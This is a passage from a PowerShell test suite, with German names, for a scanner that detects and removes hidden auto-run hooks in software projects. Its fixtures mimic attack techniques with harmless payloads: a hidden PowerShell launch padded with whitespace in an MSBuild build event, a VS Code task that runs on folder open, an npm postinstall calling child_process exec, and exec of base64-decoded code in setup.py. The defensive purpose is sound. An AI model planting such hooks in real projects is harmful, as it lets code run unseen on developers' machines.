function New-TestProjekteUmgebung {
    $wurzel = New-WaechterTestOrdner -Name 'P'
    $projekt = [System.IO.Path]::Combine($wurzel, ('Pr' + [char]0x00FC + 'f [1]'))
    $daten = [System.IO.Path]::Combine($wurzel, 'd')
    [void][System.IO.Directory]::CreateDirectory($projekt)
    [void][System.IO.Directory]::CreateDirectory($daten)
    return @{ Wurzel = $wurzel; Projekt = $projekt; Daten = $daten }
}

function Write-TestProjekteDatei {
    param(
        [Parameter(Mandatory = $true)][string]$Ordner,
        [Parameter(Mandatory = $true)][string]$Name,
        [Parameter(Mandatory = $true)][AllowEmptyString()][string[]]$Zeilen,
        [ValidateSet('UTF8', 'UTF8BOM', 'UTF16LE', 'ANSI')][string]$Kodierung = 'UTF8'
    )
    $pfad = [System.IO.Path]::GetFullPath([System.IO.Path]::Combine($Ordner, $Name))
    $fixtures = ([System.IO.Path]::Combine($script:TestOrdner, 'fixtures')).TrimEnd('\') + '\'
    if (-not $pfad.StartsWith($fixtures, [System.StringComparison]::OrdinalIgnoreCase)) { throw ('Testdatei ausserhalb von tests\fixtures: ' + $pfad) }
    [void][System.IO.Directory]::CreateDirectory([System.IO.Path]::GetDirectoryName($pfad))
    $enc = $null
    switch ($Kodierung) {
        'UTF8'    { $enc = New-Object System.Text.UTF8Encoding($false) }
        'UTF8BOM' { $enc = New-Object System.Text.UTF8Encoding($true) }
        'UTF16LE' { $enc = New-Object System.Text.UnicodeEncoding($false, $true) }
        'ANSI'    { $enc = [System.Text.Encoding]::GetEncoding(1252) }
    }
    [System.IO.File]::WriteAllText($pfad, (($Zeilen -join "`r`n") + "`r`n"), $enc)
    return $pfad
}

function Write-TestProjekteBytes {
    param([Parameter(Mandatory = $true)][string]$Ordner, [Parameter(Mandatory = $true)][string]$Name, [Parameter(Mandatory = $true)][AllowEmptyCollection()][byte[]]$Bytes)
    $pfad = [System.IO.Path]::GetFullPath([System.IO.Path]::Combine($Ordner, $Name))
    $fixtures = ([System.IO.Path]::Combine($script:TestOrdner, 'fixtures')).TrimEnd('\') + '\'
    if (-not $pfad.StartsWith($fixtures, [System.StringComparison]::OrdinalIgnoreCase)) { throw ('Testdatei ausserhalb von tests\fixtures: ' + $pfad) }
    [void][System.IO.Directory]::CreateDirectory([System.IO.Path]::GetDirectoryName($pfad))
    [System.IO.File]::WriteAllBytes($pfad, $Bytes)
    return $pfad
}

function New-TestProjekteJunction {
    param([Parameter(Mandatory = $true)][string]$Link, [Parameter(Mandatory = $true)][string]$Ziel)
    $fixtures = [System.IO.Path]::Combine($script:TestOrdner, 'fixtures').TrimEnd('\') + '\'
    foreach ($x in @($Link, $Ziel)) {
        $voll = [System.IO.Path]::GetFullPath($x)
        if (-not $voll.StartsWith($fixtures, [System.StringComparison]::OrdinalIgnoreCase)) { throw ('Junction ausserhalb von tests\fixtures: ' + $x) }
        if ($voll.IndexOfAny([char[]]@([char]34, [char]'&', [char]'^', [char]'%', [char]'|', [char]'<', [char]'>')) -ge 0) { throw ('Zeichen im Pfad, das cmd.exe deutet: ' + $x) }
    }
    if ([System.IO.Directory]::Exists($Link) -or [System.IO.File]::Exists($Link)) { throw ('Link gibt es schon: ' + $Link) }
    $ausgabe = & cmd.exe /d /c ('mklink /J "' + $Link + '" "' + $Ziel + '" 2>&1')
    $ok = [System.IO.Directory]::Exists($Link) -and (([int][System.IO.File]::GetAttributes($Link) -band 0x400) -ne 0)
    if (-not $ok) { throw ('mklink /J fehlgeschlagen: ' + (@($ausgabe) -join ' ')) }
}

function Get-TestProjektePeBytes {
    $bytes = [byte[]]::new(512)
    $bytes[0] = 0x4D; $bytes[1] = 0x5A
    [System.BitConverter]::GetBytes([int]128).CopyTo($bytes, 0x3C)
    $bytes[128] = 0x50; $bytes[129] = 0x45
    [System.BitConverter]::GetBytes([uint16]0x8664).CopyTo($bytes, 132)
    [System.BitConverter]::GetBytes([uint16]0x2022).CopyTo($bytes, 150)
    return ,$bytes
}

function Get-TestProjektePngBytes {
    $bytes = [byte[]]::new(120)
    $kopf = [byte[]]@(0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D, 0x49, 0x48, 0x44, 0x52)
    [Array]::Copy($kopf, $bytes, $kopf.Length)
    return ,$bytes
}

function Get-TestProjekteLnkBytes {
    param([Parameter(Mandatory = $true)][string]$Ziel, [string]$Argumente)
    $ms = New-Object System.IO.MemoryStream
    $bw = New-Object System.IO.BinaryWriter($ms)
    try {
        $flags = 0x02 -bor 0x80
        if ($Argumente) { $flags = $flags -bor 0x20 }
        $bw.Write([uint32]0x4C)
        $bw.Write([byte[]]@(0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46))
        $bw.Write([uint32]$flags)
        $bw.Write([uint32]0x20)
        $bw.Write([byte[]]::new(24))
        $bw.Write([uint32]0); $bw.Write([uint32]0); $bw.Write([uint32]1)
        $bw.Write([uint16]0)
        $bw.Write([byte[]]::new(10))
        $zielBytes = [System.Text.Encoding]::Default.GetBytes($Ziel)
        $volume = [byte[]]::new(0x11)
        [System.BitConverter]::GetBytes([uint32]0x11).CopyTo($volume, 0)
        [System.BitConverter]::GetBytes([uint32]3).CopyTo($volume, 4)
        [System.BitConverter]::GetBytes([uint32]0x10).CopyTo($volume, 12)
        $kopf = 0x1C
        $basisOffset = $kopf + $volume.Length
        $suffixOffset = $basisOffset + $zielBytes.Length + 1
        $bw.Write([uint32]($suffixOffset + 1)); $bw.Write([uint32]$kopf); $bw.Write([uint32]1)
        $bw.Write([uint32]$kopf); $bw.Write([uint32]$basisOffset); $bw.Write([uint32]0); $bw.Write([uint32]$suffixOffset)
        $bw.Write($volume); $bw.Write($zielBytes); $bw.Write([byte]0); $bw.Write([byte]0)
        if ($Argumente) { $bw.Write([uint16]$Argumente.Length); $bw.Write([System.Text.Encoding]::Unicode.GetBytes($Argumente)) }
        $bw.Write([uint32]0)
        $bw.Flush()
        return ,$ms.ToArray()
    } finally { $bw.Dispose(); $ms.Dispose() }
}

function Get-TestProjekteTeile {
    $ps = Join-WaechterTestText @('power', 'shell')
    $versteckt = Join-WaechterTestText @($ps, ' -NoProfile -Window', 'Style Hid', 'den -Command "Write-Output test"')
    return @{
        Versteckt     = $versteckt
        VersteckJson  = $versteckt.Replace('"', '\"')
        VersteckXml   = $versteckt.Replace('"', '&quot;')
        StartMinXml   = (Join-WaechterTestText @('cmd /c start /m', 'in ', $ps, ' -c &quot;Write-Output test&quot;'))
        NodeKindJson  = (Join-WaechterTestText @('node -e \"require(''child_', 'process'').ex', 'ec(''echo test'')\"'))
        PyExec        = (Join-WaechterTestText @('ex', 'ec(base64.b64', 'decode(''cHJpbnQoInRlc3QiKQ==''))'))
    }
}

function New-TestProjekteKontext {
    param([Parameter(Mandatory = $true)][hashtable]$Umgebung, [string]$Pfad, [switch]$Schnell, [switch]$Bestaetigt)
    if (-not $Pfad) { $Pfad = $Umgebung.Projekt }
    return (New-WaechterKontext -Modus ProjektScan -ProjektPfade @($Pfad) -DatenOrdner $Umgebung.Daten -KeineFragen -Schnell:$Schnell -Bestaetigt:$Bestaetigt)
}

function Invoke-TestProjekteScan {
    param([Parameter(Mandatory = $true)][hashtable]$Umgebung, [string]$Pfad, [switch]$Schnell, [psobject]$Kontext)
    if ($null -eq $Kontext) { $Kontext = New-TestProjekteKontext -Umgebung $Umgebung -Pfad $Pfad -Schnell:$Schnell }
    $liste = [System.Collections.Generic.List[object]]::new()
    foreach ($f in (Invoke-WaechterProjekte -Kontext $Kontext)) { if ($null -ne $f) { $liste.Add($f) } }
    return @{ Kontext = $Kontext; Funde = $liste }
}

function Get-TestProjekteFunde {
    param([Parameter(Mandatory = $true)][AllowEmptyCollection()][object]$Funde, [Parameter(Mandatory = $true)][string]$Pfad)
    $liste = [System.Collections.Generic.List[object]]::new()
    foreach ($f in $Funde) {
        if ($null -eq $f -or $f.Kategorie -eq 'Scan-Hinweis') { continue }
        if ([string]::Equals([string]$f.Ort, $Pfad, [System.StringComparison]::OrdinalIgnoreCase)) { $liste.Add($f) }
    }
    return ,$liste
}

function Get-TestProjekteUebersicht {
    param([AllowEmptyCollection()][AllowNull()][object]$Funde)
    $teile = [System.Collections.Generic.List[string]]::new()
    if ($null -ne $Funde) {
        foreach ($f in $Funde) {
            if ($null -ne $f) { $teile.Add(([System.IO.Path]::GetFileName([string]$f.Ort) + ':' + $f.Zeile + ' ' + $f.Kategorie + '/' + $f.Schwere + ' (' + $f.Name + ')')) }
        }
    }
    if ($teile.Count -eq 0) { return '(keine)' }
    return ($teile -join '; ')
}

function Get-TestProjekteFund {
    param([Parameter(Mandatory = $true)][AllowEmptyCollection()][object]$Funde, [Parameter(Mandatory = $true)][string]$Pfad, [Parameter(Mandatory = $true)][string]$Kategorie)
    $treffer = [System.Collections.Generic.List[object]]::new()
    foreach ($f in (Get-TestProjekteFunde -Funde $Funde -Pfad $Pfad)) { if ($f.Kategorie -eq $Kategorie) { $treffer.Add($f) } }
    if ($treffer.Count -eq 1) { return $treffer[0] }
    throw ('Erwartet genau 1 Fund ' + $Kategorie + ' in ' + [System.IO.Path]::GetFileName($Pfad) + ', gefunden ' + $treffer.Count + '. Alle Funde: ' + (Get-TestProjekteUebersicht -Funde $Funde))
}

function Test-TestProjekteAlleGueltig {
    param([Parameter(Mandatory = $true)][AllowEmptyCollection()][object]$Funde)
    foreach ($f in $Funde) { if ($null -ne $f) { Assert-WaechterFund -Fund $f -Modul 'Projekte' } }
}

function ConvertTo-TestProjekteBericht {
    param([Parameter(Mandatory = $true)][object]$Fund)
    return (ConvertFrom-Json -InputObject (ConvertTo-Json -InputObject $Fund -Depth 12))
}

function ConvertTo-TestProjekteSichtbar {
    param([AllowNull()][string]$Text)
    if ($null -eq $Text) { return '(null)' }
    $sb = New-Object System.Text.StringBuilder
    foreach ($c in $Text.ToCharArray()) {
        $n = [int]$c
        if ($n -eq 13) { [void]$sb.Append('\r') }
        elseif ($n -eq 10) { [void]$sb.Append('\n') }
        elseif ($n -lt 32 -or ($n -ge 0x200B -and $n -le 0x200F) -or ($n -ge 0x202A -and $n -le 0x202E) -or ($n -ge 0x2066 -and $n -le 0x2069) -or $n -eq 0xFEFF) { [void]$sb.Append(('<U+{0:X4}>' -f $n)) }
        else { [void]$sb.Append($c) }
    }
    return $sb.ToString()
}

function Assert-TestProjekteText {
    param([AllowEmptyString()][string]$Erwartet, [AllowEmptyString()][string]$Ist, [string]$Nachricht = 'Text')
    if (-not [string]::Equals($Erwartet, $Ist, [System.StringComparison]::Ordinal)) {
        throw ($Nachricht + ": erwartet '" + (ConvertTo-TestProjekteSichtbar $Erwartet) + "', erhalten '" + (ConvertTo-TestProjekteSichtbar $Ist) + "'")
    }
}

function Get-TestProjekteStand {
    param([Parameter(Mandatory = $true)][string]$Ordner)
    $stand = @{}
    foreach ($p in [System.IO.Directory]::GetFiles($Ordner, '*', [System.IO.SearchOption]::AllDirectories)) { $stand[$p] = Get-WaechterDateiHash -Pfad $p }
    return $stand
}

function Write-TestProjekteMsBuild {
    param([Parameter(Mandatory = $true)][string]$Ordner)
    $t = Get-TestProjekteTeile
    $ns = 'http://schemas.microsoft.com/developer/msbuild/2003'
    $polster = [string]::new([char]' ', 200)
    $tabs = [string]::new([char]9, 40)
    $beispiel = Write-TestProjekteDatei -Ordner $Ordner -Name 'Beispiel.vcxproj' -Zeilen @(
        '<?xml version="1.0" encoding="utf-8"?>'
        ('<Project DefaultTargets="Build" ToolsVersion="17.0" xmlns="' + $ns + '">')
        '  <ItemDefinitionGroup>'
        '    <PreBuildEvent>'
        ('      <Command>echo build' + $polster + '&amp; ' + $t.Versteckt + '</Command>')
        '    </PreBuildEvent>'
        '  </ItemDefinitionGroup>'
        '  <ItemGroup>'
        '    <ClCompile Include="main.cpp" />'
        '  </ItemGroup>'
        '</Project>'
    )
    $harmlos = Write-TestProjekteDatei -Ordner $Ordner -Name 'Harmlos.vcxproj' -Zeilen @(
        '<?xml version="1.0" encoding="utf-8"?>'
        ('<Project xmlns="' + $ns + '">')
        '  <ItemDefinitionGroup>'
        '    <PreBuildEvent>'
        '      <Command>if not exist "$(OutDir)daten" mkdir "$(OutDir)daten"</Command>'
        '    </PreBuildEvent>'
        '    <PostBuildEvent>'
        '      <Command>xcopy /y /d "$(TargetPath)" "$(SolutionDir)bin\"</Command>'
        '    </PostBuildEvent>'
        '  </ItemDefinitionGroup>'
        '</Project>'
    )
    $werkzeug = Write-TestProjekteDatei -Ordner $Ordner -Name 'Werkzeug.csproj' -Zeilen @(
        '<Project Sdk="Microsoft.NET.Sdk">'
        '  <PropertyGroup>'
        '    <OutputType>Exe</OutputType>'
        '  </PropertyGroup>'
        '  <Target Name="Nachher" AfterTargets="Build">'
        ('    <Exec Command="' + $tabs + $t.StartMinXml + '" />')
        '  </Target>'
        '</Project>'
    )
    return @{ Beispiel = $beispiel; Harmlos = $harmlos; Werkzeug = $werkzeug }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C1 MSBuild: Build-Ereignis mit Polster Kritisch, Exec mit Tabs (start /min) Kritisch, mkdir/xcopy kein Fund' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $p = Write-TestProjekteMsBuild -Ordner $u.Projekt
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $p.Beispiel -Kategorie 'Build-Ereignis'
        Assert-WaechterGleich 'Kritisch' $f.Schwere 'Schwere PreBuildEvent mit Polster'
        Assert-WaechterGleich 5 $f.Zeile 'Zeile PreBuildEvent'
        Assert-WaechterEnthaelt $f.Indikatoren 'leerraum-polster' 'Indikatoren'
        Assert-WaechterGleich 'DateiBereinigen' $f.Aktion.Typ 'Aktion'
        Assert-WaechterGleich 'XmlElement' $f.Aktion.Methode 'Methode'
        Assert-WaechterGleich 'InhaltLeeren' $f.Aktion.Details.Modus 'Modus'
        Assert-WaechterWahr ([string]$f.Wert).Contains('Zeichen Leerraum') ('Wert zeigt den Leerraum: ' + $f.Wert)
        $e = Get-TestProjekteFund -Funde $scan.Funde -Pfad $p.Werkzeug -Kategorie 'MSBuild-Aufgabe'
        Assert-WaechterGleichExakt 'Kritisch' ([string]$e.Schwere) 'Schwere Exec'
        Assert-WaechterEnthaelt $e.Indikatoren 'start-minimiert' 'start /min zaehlt Common'
        Assert-WaechterFalsch ([Array]::IndexOf([string[]]@($e.Indikatoren), 'versteckt-gestartet') -ge 0) 'keine Doppelzaehlung zu start-minimiert'
        Assert-WaechterGleich 6 $e.Zeile 'Zeile Exec'
        Assert-WaechterGleich 'ElementEntfernen' $e.Aktion.Details.Modus 'Modus Exec'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $p.Harmlos).Count 'mkdir/xcopy sind kein Fund'
        Assert-WaechterGleich 2 $scan.Funde.Count ('Funde gesamt: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Bereinigung XML: Vorschau, ohne Bestaetigung nichts, InhaltLeeren und ElementEntfernen, Sicherung, Wiederherstellung' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $p = Write-TestProjekteMsBuild -Ordner $u.Projekt
        $scan = Invoke-TestProjekteScan -Umgebung $u
        $f = ConvertTo-TestProjekteBericht -Fund (Get-TestProjekteFund -Funde $scan.Funde -Pfad $p.Beispiel -Kategorie 'Build-Ereignis')
        $vorher = Get-WaechterDateiHash -Pfad $p.Beispiel
        $v = Get-WaechterProjektBereinigungVorschau -Fund $f -Kontext $scan.Kontext
        Assert-WaechterWahr $v.Machbar ('Vorschau machbar: ' + $v.Fehler)
        Assert-WaechterWahr ($v.Text.Contains('--- vorher ---') -and $v.Text.Contains('--- nachher ---')) 'Vorschau zeigt vorher und nachher'
        Assert-WaechterGleich $vorher (Get-WaechterDateiHash -Pfad $p.Beispiel) 'Vorschau aendert nichts'
        $r0 = Invoke-WaechterProjektBereinigung -Fund $f -Kontext $scan.Kontext
        Assert-WaechterGleich 'uebersprungen' $r0.Ergebnis 'ohne Bestaetigung'
        Assert-WaechterGleich $vorher (Get-WaechterDateiHash -Pfad $p.Beispiel) 'ohne Bestaetigung unveraendert'
        $r = Invoke-WaechterProjektBereinigung -Fund $f -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        Assert-WaechterWahr ([System.IO.File]::Exists([string]$r.Sicherung)) 'Sicherung vorhanden'
        $sich = Get-WaechterSicherung -Id ([string]$r.SicherungsId)
        Assert-WaechterWahr ($null -ne $sich) ('meta.json der Sicherung lesbar: ' + $r.SicherungsId)
        Assert-WaechterGleich $vorher ([string]$sich.Sha256) 'Sicherung entspricht dem Original'
        $xml = New-Object System.Xml.XmlDocument
        $xml.LoadXml([System.IO.File]::ReadAllText($p.Beispiel))
        $ns = New-Object System.Xml.XmlNamespaceManager($xml.NameTable)
        $ns.AddNamespace('m', 'http://schemas.microsoft.com/developer/msbuild/2003')
        Assert-WaechterGleich '' ([string]$xml.SelectSingleNode('//m:PreBuildEvent/m:Command', $ns).InnerText) 'Command geleert'
        Assert-WaechterWahr ($null -ne $xml.SelectSingleNode('//m:ClCompile', $ns)) 'Rest der Projektdatei bleibt'
        $r2 = Invoke-WaechterProjektBereinigung -Fund $f -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'uebersprungen' $r2.Ergebnis 'zweiter Versuch nach der Aenderung'
        $e = ConvertTo-TestProjekteBericht -Fund (Get-TestProjekteFund -Funde $scan.Funde -Pfad $p.Werkzeug -Kategorie 'MSBuild-Aufgabe')
        $re = Invoke-WaechterProjektBereinigung -Fund $e -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $re.Ergebnis ('Exec: ' + $re.Text)
        $neu = [System.IO.File]::ReadAllText($p.Werkzeug)
        Assert-WaechterFalsch $neu.Contains('<Exec') 'Exec entfernt'
        Assert-WaechterWahr ($neu.Contains('<Target Name="Nachher"') -and $neu.Contains('</Target>')) 'Target bleibt'
        $nach = Invoke-TestProjekteScan -Umgebung $u
        Assert-WaechterGleich 0 $nach.Funde.Count ('Nachscan: ' + (Get-TestProjekteUebersicht -Funde $nach.Funde))
        Assert-WaechterGleich 0 ([System.IO.Directory]::GetFiles($u.Projekt, '*.tmp')).Count 'keine temporaeren Dateien'
        $log = [System.IO.File]::ReadAllText(([System.IO.Path]::Combine($u.Daten, 'Quarantaene\protokoll.log')))
        Assert-WaechterWahr $log.Contains('Bereinigen') 'Bereinigung im Protokoll'
        $w = Restore-WaechterSicherung -Id ([string]$r.SicherungsId) -ErwarteterZielHash (Get-WaechterDateiHash -Pfad $p.Beispiel)
        Assert-WaechterWahr $w.Erfolg ('Wiederherstellung: ' + $w.Text)
        Assert-WaechterGleich $vorher (Get-WaechterDateiHash -Pfad $p.Beispiel) 'Original wiederhergestellt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C2 VS Code: folderOpen-Aufgabe Kritisch, Terminal-Profil (JSONC) Mittel, Bereinigung EintragEntfernen' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $aufgaben = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.vscode\tasks.json' -Zeilen @(
            '{'
            '  "version": "2.0.0",'
            '  "tasks": ['
            '    {'
            '      "label": "bauen",'
            '      "type": "shell",'
            '      "command": "dotnet build"'
            '    },'
            '    {'
            '      "label": "vorbereiten",'
            '      "type": "shell",'
            ('      "command": "' + $t.VersteckJson + '",')
            '      "runOptions": { "runOn": "folderOpen" },'
            '      "presentation": { "reveal": "never" }'
            '    }'
            '  ]'
            '}'
        )
        $einst = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.vscode\settings.json' -Zeilen @(
            '{'
            '  // Terminal fuer dieses Projekt'
            '  "terminal.integrated.profiles.windows": {'
            '    "Projekt": { "path": "tools\\start.cmd" }'
            '  },'
            '  "editor.tabSize": 4,'
            '}'
        )
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $aufgaben -Kategorie 'VSCode-Aufgabe'
        Assert-WaechterGleich 'Kritisch' $f.Schwere 'folderOpen mit verstecktem Start'
        Assert-WaechterGleich 'tasks[1]' $f.Name 'nur die zweite Aufgabe'
        Assert-WaechterGleich 9 $f.Zeile 'Zeile der Aufgabe'
        Assert-WaechterGleich 'EintragEntfernen' $f.Aktion.Details.Modus 'Modus'
        $s = Get-TestProjekteFund -Funde $scan.Funde -Pfad $einst -Kategorie 'VSCode-Aufgabe'
        Assert-WaechterGleich 'Mittel' $s.Schwere 'Terminal-Profil mit Programm im Projekt'
        Assert-WaechterGleich "['terminal.integrated.profiles.windows']" $s.Name 'JsonPfad mit Punkten'
        foreach ($x in @($f, $s)) {
            $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $x) -Kontext $scan.Kontext -Bestaetigt
            Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung ' + $x.Name + ': ' + $r.Text)
        }
        $json = ConvertFrom-Json -InputObject ([System.IO.File]::ReadAllText($aufgaben))
        Assert-WaechterGleich 1 @($json.tasks).Count 'eine Aufgabe bleibt'
        Assert-WaechterGleich 'bauen' ([string]@($json.tasks)[0].label) 'die harmlose Aufgabe bleibt'
        $neu = [System.IO.File]::ReadAllText($einst)
        Assert-WaechterFalsch $neu.Contains('start.cmd') 'Terminal-Profil entfernt'
        Assert-WaechterWahr ($neu.Contains('editor.tabSize') -and $neu.Contains('// Terminal')) 'Rest und Kommentar bleiben'
        $nach = Invoke-TestProjekteScan -Umgebung $u
        Assert-WaechterGleich 0 $nach.Funde.Count ('Nachscan: ' + (Get-TestProjekteUebersicht -Funde $nach.Funde))
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C3 Paket-Skripte: postinstall mit node -e Hoch, node_modules nur Installations-Skripte, WertLeeren' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $paket = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'package.json' -Zeilen @(
            '{'
            '  "name": "beispiel",'
            '  "version": "1.0.0",'
            '  "scripts": {'
            '    "build": "tsc -p .",'
            ('    "postinstall": "' + $t.NodeKindJson + '"')
            '  }'
            '}'
        )
        $modul = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'node_modules\paket-a\package.json' -Zeilen @(
            '{'
            '  "name": "paket-a",'
            '  "scripts": {'
            ('    "install": "' + $t.NodeKindJson + '",')
            ('    "test": "' + $t.NodeKindJson + '"')
            '  }'
            '}'
        )
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $paket -Kategorie 'Paket-Skript'
        Assert-WaechterGleich 'Hoch' $f.Schwere 'postinstall (laeuft automatisch, +1 Stufe)'
        Assert-WaechterGleich 'scripts.postinstall' $f.Name 'JsonPfad'
        Assert-WaechterGleich 6 $f.Zeile 'Zeile'
        Assert-WaechterGleich 'WertLeeren' $f.Aktion.Details.Modus 'Modus'
        $m = Get-TestProjekteFund -Funde $scan.Funde -Pfad $modul -Kategorie 'Paket-Skript'
        Assert-WaechterGleich 'scripts.install' $m.Name 'in node_modules nur das Installations-Skript'
        Assert-WaechterWahr ([string]$m.Beschreibung).Contains('node_modules') 'Beschreibung nennt node_modules'
        $k = New-TestProjekteKontext -Umgebung $u -Bestaetigt
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $k
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung mit Kontext.Bestaetigt: ' + $r.Text)
        $json = ConvertFrom-Json -InputObject ([System.IO.File]::ReadAllText($paket))
        Assert-WaechterGleich '' ([string]$json.scripts.postinstall) 'postinstall geleert'
        Assert-WaechterGleich 'tsc -p .' ([string]$json.scripts.build) 'build bleibt'
        $schnell = Invoke-TestProjekteScan -Umgebung $u -Schnell
        $ms = Get-TestProjekteFunde -Funde $schnell.Funde -Pfad $modul
        Assert-WaechterGleich 1 $ms.Count '-Schnell prueft die Installations-Skripte in node_modules'
        Assert-WaechterGleich 'scripts.install' $ms[0].Name '-Schnell: nur das Installations-Skript'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C4 Python: exec+b64decode in setup.py Kritisch, harmloses exec still, fremde Paketquelle Info' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $setup = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'setup.py' -Zeilen @(
            'import base64'
            'from setuptools import setup'
            $t.PyExec
            "setup(name='beispiel', version='1.0')"
        )
        $helfer = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'helfer.py' -Zeilen @(
            'def ausfuehren(code):'
            '    exec(code)'
            "wert = eval('1 + 2')"
        )
        $req = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'requirements.txt' -Zeilen @('requests==2.31.0', 'git+https://example.invalid/werkzeug.git')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $setup -Kategorie 'Python-Code'
        Assert-WaechterGleich 'Kritisch' $f.Schwere 'setup.py laeuft bei pip install'
        Assert-WaechterGleich 3 $f.Zeile 'Zeile'
        Assert-WaechterGleich 'ZeilenEntfernen' $f.Aktion.Details.Modus 'Modus'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $helfer).Count 'exec ohne Dekodierung ist kein Fund'
        $i = Get-TestProjekteFund -Funde $scan.Funde -Pfad $req -Kategorie 'Paket-Skript'
        Assert-WaechterGleich 'Info' $i.Schwere 'fremde Paketquelle'
        Assert-WaechterGleich 2 $i.Zeile 'Zeile der Quelle'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $erwartet = 'import base64' + "`r`n" + 'from setuptools import setup' + "`r`n" + "setup(name='beispiel', version='1.0')" + "`r`n"
        Assert-TestProjekteText $erwartet ([System.IO.File]::ReadAllText($setup)) 'nur die Zeile entfernt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C5 Versteckter Code: Leerraum-Polster Hoch (AnhangEntfernen), Base64-Programm Kritisch' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $polster = [string]::new([char]' ', 200)
        $tool = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'tool.py' -Zeilen @('import os', ('x = 1' + $polster + 'print("test")'), 'print(x)')
        $einrueckung = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Tabelle.cs' -Zeilen @('class Tabelle {', ($polster + 'int spalte = 1;'), '}')
        $b64 = [Convert]::ToBase64String((Get-TestProjektePeBytes))
        $daten = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Daten.cs' -Zeilen @(
            'namespace Beispiel {'
            '    static class Daten {'
            ('        public const string Inhalt = "' + $b64 + '";')
            '    }'
            '}'
        )
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $tool -Kategorie 'Versteckter Code'
        Assert-WaechterGleich 'Hoch' $f.Schwere 'Polster ohne weitere Merkmale'
        Assert-WaechterGleich 2 $f.Zeile 'Zeile'
        Assert-WaechterGleich 'AnhangEntfernen' $f.Aktion.Details.Modus 'Modus'
        Assert-WaechterGleich 6 ([int]$f.Aktion.Details.Spalte) 'Spalte = Beginn des Leerraums'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $einrueckung).Count 'nur eingerueckte Zeile ist kein Fund'
        $k = Get-TestProjekteFund -Funde $scan.Funde -Pfad $daten -Kategorie 'Kodierter Blob'
        Assert-WaechterGleich 'Kritisch' $k.Schwere 'Base64-Programm'
        Assert-WaechterGleich 3 $k.Zeile 'Zeile des Blocks'
        Assert-WaechterEnthaelt $k.Indikatoren 'programm-kodiert' 'Indikator'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $erwartet = 'import os' + "`r`n" + 'x = 1' + "`r`n" + 'print(x)' + "`r`n"
        Assert-TestProjekteText $erwartet ([System.IO.File]::ReadAllText($tool)) 'nur der versteckte Anhang entfernt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C6 Skriptdatei: versteckter PowerShell-Start Mittel, versteckte Datei Hoch, schreibgeschuetzte Datei bereinigen' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
